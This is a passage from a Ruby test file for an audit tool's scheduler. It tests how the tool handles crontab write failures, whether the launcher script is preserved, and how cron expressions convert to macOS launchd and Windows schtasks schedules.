    scheduler.stub(:read_user_crontab, { ok: true, content: "" }) do
      scheduler.stub(:write_user_crontab, failed_write) do
        result = scheduler.install!
        refute result[:ok]
        assert_includes result[:stderr], "crontab write failed"
      end
    end
    refute_path_exists launcher_path

    # Update failure when cron-run.sh already existed must keep it intact.
    File.write(launcher_path, "#!/bin/sh\n")
    scheduler.stub(:read_user_crontab, { ok: true, content: "" }) do
      scheduler.stub(:write_user_crontab, failed_write) do
        result = scheduler.install!
        refute result[:ok]
      end
    end
    assert_path_exists launcher_path
  end

  private

  # Cron conversion semantics: each expression is checked on all three
  # backends for native-support reporting, warnings, and the generated
  # schedule. Conversions that change meaning must emit a clear warning.
  def cron_conversion_result(platform, expr)
    scheduler = AuditManager::Scheduler.new(@config, os: platform)
    item = { "id" => "cron-case", "cron_expr" => expr }
    schedule =
      begin
        case platform
        when :macos
          scheduler.send(:cron_to_launchd_calendar, scheduler.parse_cron(expr))
        when :windows
          scheduler.send(:cron_to_schtasks_schedule, scheduler.parse_cron(expr))
        else
          scheduler.send(:validated_cron_expr, expr)
        end
      rescue AuditManager::ValidationError
        :validation_error
      end
    warning =
      if platform == :linux
        scheduler.send(:cron_warnings).last
      else
        scheduler.cron_warning(item, :job, platform)
      end
    {
      supported: platform == :linux ? nil : scheduler.cron_natively_supported?(expr, platform),
      warning: warning,
      schedule: schedule
    }
  end
end
